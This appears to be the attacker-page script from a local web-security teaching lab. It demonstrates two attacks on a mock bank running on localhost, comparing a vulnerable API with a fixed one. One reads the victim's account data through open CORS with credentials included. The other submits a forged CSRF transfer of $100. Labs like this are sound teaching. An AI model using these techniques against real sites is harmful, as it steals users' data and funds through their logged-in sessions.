// Malicious page: abuses the victim's open bank session.
// Only two targets exist: ?target=fixed points at the fixed API
const fixed = new URLSearchParams(location.search).get('target') === 'fixed';
const API = fixed ? 'http://localhost:8081' : 'http://localhost:8080';
const loot = document.querySelector('#loot');
document.querySelector('#csrf').action = `${API}/api/transfers`;

// Open CORS: the attacker can READ the victim's data.
document.querySelector('#steal').addEventListener('click', async () => {
  try {
    const response = await fetch(`${API}/api/me`, { credentials: 'include' });
    loot.textContent = `${response.status} ${await response.text()}`;
  } catch {
    loot.textContent = 'El navegador bloqueó la lectura.';
  }
});

// CSRF: the attacker can ACT on the victim's behalf.
document.querySelector('#claim').addEventListener('click', () => {
  document.querySelector('#csrf').submit();
  loot.textContent = 'Transferencia de $100 a la cuenta 3 enviada.';
});

// The lab loads this page in a frame, so the attack really comes from this origin
const LAB = 'http://localhost:3000';
const auto = new URLSearchParams(location.search).get('auto');
const report = (text) => window.parent.postMessage(text, LAB);

if (auto === 'cors') {
  fetch(`${API}/api/me`, { credentials: 'include' })
    .then(async (response) => report(`${response.status} ${await response.text()}`), () => report('blocked'));
} else if (auto === 'csrf') {
  document.querySelector('iframe').addEventListener('load', () => report('sent'));
  document.querySelector('#csrf').submit();
}
